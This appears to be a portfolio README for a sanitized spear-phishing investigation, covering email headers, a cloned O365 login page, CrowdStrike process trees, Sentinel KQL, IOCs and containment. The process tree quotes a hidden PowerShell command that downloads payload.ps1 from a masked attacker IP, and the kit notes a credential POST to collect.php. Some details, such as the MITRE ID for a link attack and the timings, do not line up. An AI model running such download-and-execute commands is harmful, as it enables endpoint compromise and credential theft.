![Phishing Investigation Header](header.png)

# 🎣 Phishing Investigation Report — Case Study

> **Author:** Priyam Patel | SOC Analyst | DFIR  
> **Tools Used:** Microsoft Sentinel, CrowdStrike Falcon, VirusTotal, MISP, MXToolbox, URLScan.io  
> **MITRE ATT&CK Coverage:** T1566.001, T1078, T1059.001, T1071.001  
> **Status:** Sanitized — All IOCs, IPs, domains, and user data anonymized

---

## 📋 Case Summary

| Field | Detail |
|-------|--------|
| Incident Type | Spear Phishing with Credential Harvesting |
| Severity | High |
| Affected Users | 3 (1 confirmed compromise) |
| Detection Source | Microsoft Sentinel — Phishing Email Alert |
| Time to Detect | 22 minutes |
| Time to Contain | 47 minutes |
| MTTR | 69 minutes |

---

## 🔍 Investigation Workflow

```
Alert Triggered
      │
      ▼
Email Header Analysis ──► Sender Spoofing Confirmed
      │
      ▼
URL/Link Analysis ──► Credential Harvesting Page (URLScan.io)
      │
      ▼
Endpoint Investigation ──► CrowdStrike Falcon Process Tree
      │
      ▼
Identity Investigation ──► Azure AD Signin Logs (Sentinel KQL)
      │
      ▼
IOC Extraction ──► MISP + VirusTotal Correlation
      │
      ▼
Containment ──► Block IP/Domain + Force Password Reset
      │
      ▼
Report + MITRE Mapping
```

---

## 📧 Phase 1 — Email Header Analysis

### Indicators of Spoofing

```
From:       "IT Support" <it-support@company-helpdesk[.]net>       ← Lookalike domain
Reply-To:   attacker@protonmail[.]com                              ← Mismatch
Return-Path: bounce@malicious-relay[.]ru                           ← Suspicious relay
Received:   from mail[.]malicious-relay[.]ru (185.220.xxx.xxx)
X-Mailer:   PHPMailer 6.1.8                                        ← Bulk mail tool
SPF:        FAIL                                                    ← Not authorized sender
DKIM:       NONE                                                    ← No signature
DMARC:      FAIL (p=none)                                          ← Policy not enforced
```

### Key Findings
- **SPF/DKIM/DMARC all failed** — sender not authorized
- **Lookalike domain** registered 3 days before attack (`company-helpdesk[.]net`)
- **PHPMailer** commonly used in phishing campaigns
- **Reply-To mismatch** — designed to redirect victim replies to attacker

---

## 🌐 Phase 2 — URL & Payload Analysis

### Malicious URL (Sanitized)

```
hxxps://company-helpdesk[.]net/secure/login?token=eyJhbGc[REDACTED]
```

### URLScan.io Findings

| Property | Value |
|----------|-------|
| Page Title | "Microsoft 365 — Secure Login" |
| IP Address | 185.220.xxx.xxx |
| ASN | AS[REDACTED] — Bulletproof hosting |
| Country | RU |
| Page Type | Credential Harvesting Form |
| Certificate | Let's Encrypt (issued 3 days prior) |
| Similar Domains | 4 other lookalike domains identified |

### Phishing Kit Indicators
- Cloned Microsoft O365 login page
- JavaScript keylogger capturing credentials on submit
- POST request to `hxxps://185.220.xxx.xxx/collect.php`
- Redirects to legitimate Microsoft after credential theft

---

## 💻 Phase 3 — Endpoint Investigation (CrowdStrike Falcon)

### Process Tree (Victim Endpoint — Sanitized)

```
outlook.exe (PID: 4821)
  └── chrome.exe (PID: 7341)
        └── chrome.exe --renderer (PID: 7892)
              └── [URL opened: hxxps://company-helpdesk[.]net/...]
```

### Suspicious Activity Post-Click

```
chrome.exe
  └── cmd.exe /c powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden
        └── powershell.exe
              └── Invoke-WebRequest hxxps://185.220.xxx.xxx/payload.ps1
                    └── rundll32.exe [suspicious DLL execution]
```

### CrowdStrike Detection Alerts Triggered
- `SUSPICIOUS_POWERSHELL_EXECUTION` — Severity: High
- `POWERSHELL_ENCODED_COMMAND` — Severity: High  
- `RUNDLL32_NETWORK_CONNECTION` — Severity: Medium

---

## 👤 Phase 4 — Identity Investigation (Microsoft Sentinel)

### KQL Query Used

```kql
SigninLogs
| where TimeGenerated > ago(24h)
| where UserPrincipalName == "victim@[REDACTED].com"
| project TimeGenerated, UserPrincipalName, IPAddress, Location, 
          AppDisplayName, ResultType, ResultDescription, RiskLevelDuringSignIn
| order by TimeGenerated desc
```

### Findings

| Time | IP | Location | Result | Risk |
|------|----|----------|--------|------|
| 09:14 UTC | 10.x.x.x | India (Expected) | Success | None |
| 09:37 UTC | 185.220.xxx.xxx | Russia | Success | High |
| 09:38 UTC | 185.220.xxx.xxx | Russia | Success | High |
| 09:41 UTC | 10.x.x.x | India (Expected) | Success | None |

**Impossible Travel Detected:** 23-minute gap between India and Russia logins — physically impossible.

---

## 🔗 Phase 5 — IOC Correlation

### Extracted IOCs

See [`/iocs/ioc-list.csv`](./iocs/ioc-list.csv) for full list.

| Type | Indicator | Confidence | Source |
|------|-----------|------------|--------|
| Domain | company-helpdesk[.]net | High | URLScan, VirusTotal |
| IP | 185.220.xxx.xxx | High | VirusTotal, MISP |
| URL | hxxps://company-helpdesk[.]net/secure/login | High | Manual |
| Email | it-support@company-helpdesk[.]net | High | Header Analysis |
| Hash (MD5) | d41d8cd98f00b204e9800998[REDACTED] | Medium | CrowdStrike |
| URL | hxxps://185.220.xxx.xxx/collect.php | High | Proxy Logs |

### VirusTotal Results
- Domain flagged by **14/89 vendors**
- IP flagged by **31/89 vendors** — associated with known phishing campaigns
- Hash flagged by **0/72 vendors** — possible new variant or false negative

---

## 🛡️ Phase 6 — Containment & Remediation

### Immediate Actions Taken

| Action | Tool | Time |
|--------|------|------|
| Block malicious IP | FortiGate Firewall | T+5 min |
| Block malicious domain | Radware WAF | T+7 min |
| Force password reset | Azure AD | T+15 min |
| Revoke active sessions | Azure AD | T+15 min |
| Isolate endpoint | CrowdStrike Falcon | T+20 min |
| Alert other users | Email notification | T+25 min |

### Remediation Steps
1. Endpoint reimaged after forensic copy
2. MFA enforced on affected account
3. DMARC policy tightened to `p=reject`
4. Phishing simulation training scheduled for affected department
5. Sentinel detection rule updated with new IOCs

---

## 🗺️ MITRE ATT&CK Mapping

| Technique ID | Technique Name | Phase | Evidence |
|-------------|----------------|-------|---------|
| T1566.001 | Spearphishing Attachment | Initial Access | Phishing email with malicious link |
| T1078 | Valid Accounts | Defense Evasion | Stolen credentials used for login |
| T1059.001 | PowerShell | Execution | Hidden PowerShell execution post-click |
| T1071.001 | Web Protocols | C2 | HTTP POST to attacker server |
| T1539 | Steal Web Session Cookie | Credential Access | JavaScript cookie harvesting |
| T1110.003 | Password Spraying | Credential Access | Attempted on other accounts |

---

## 📊 Timeline

```
08:47 — Phishing email delivered to 3 users
09:09 — User 1 clicks malicious link
09:14 — Credentials entered on phishing page
09:37 — Attacker logs in from Russia (Sentinel alert triggered)
09:38 — Attacker accesses SharePoint, Outlook
09:59 — SOC analyst begins investigation
10:21 — Containment complete
10:48 — Incident closed, report drafted
```

---

## 📁 Repository Structure

```
phishing-investigation-report/
├── README.md                    ← This file (full case study)
├── report/
│   └── phishing-investigation-report.pdf   ← Professional PDF report
├── iocs/
│   └── ioc-list.csv            ← All IOCs in structured format
├── docs/
│   ├── email-header-analysis.md
│   └── kql-queries-used.md
└── screenshots/
    └── README.md               ← Note: screenshots sanitized/removed
```

---

## 🔧 Tools Used

| Tool | Purpose |
|------|---------|
| Microsoft Sentinel | SIEM — alert source, KQL investigation |
| CrowdStrike Falcon | EDR — endpoint process tree, containment |
| VirusTotal | IOC reputation check |
| MISP | Threat intelligence correlation |
| URLScan.io | URL/page analysis |
| MXToolbox | Email header analysis |
| Azure AD | Identity investigation |
| FortiGate Firewall | IP/domain blocking |
| Radware Cloud WAF | Web application protection |

---

## 👨‍💻 Author

**Priyam Patel** — SOC Analyst | DFIR | Microsoft Sentinel | CrowdStrike  
📧 priyampatel9911@gmail.com  
🔗 [LinkedIn](https://www.linkedin.com/in/priyampat3l)  
🐙 [GitHub](https://github.com/priyam001)

> *All case study data is sanitized and anonymized. No real organizational data, credentials, or PII is included.*
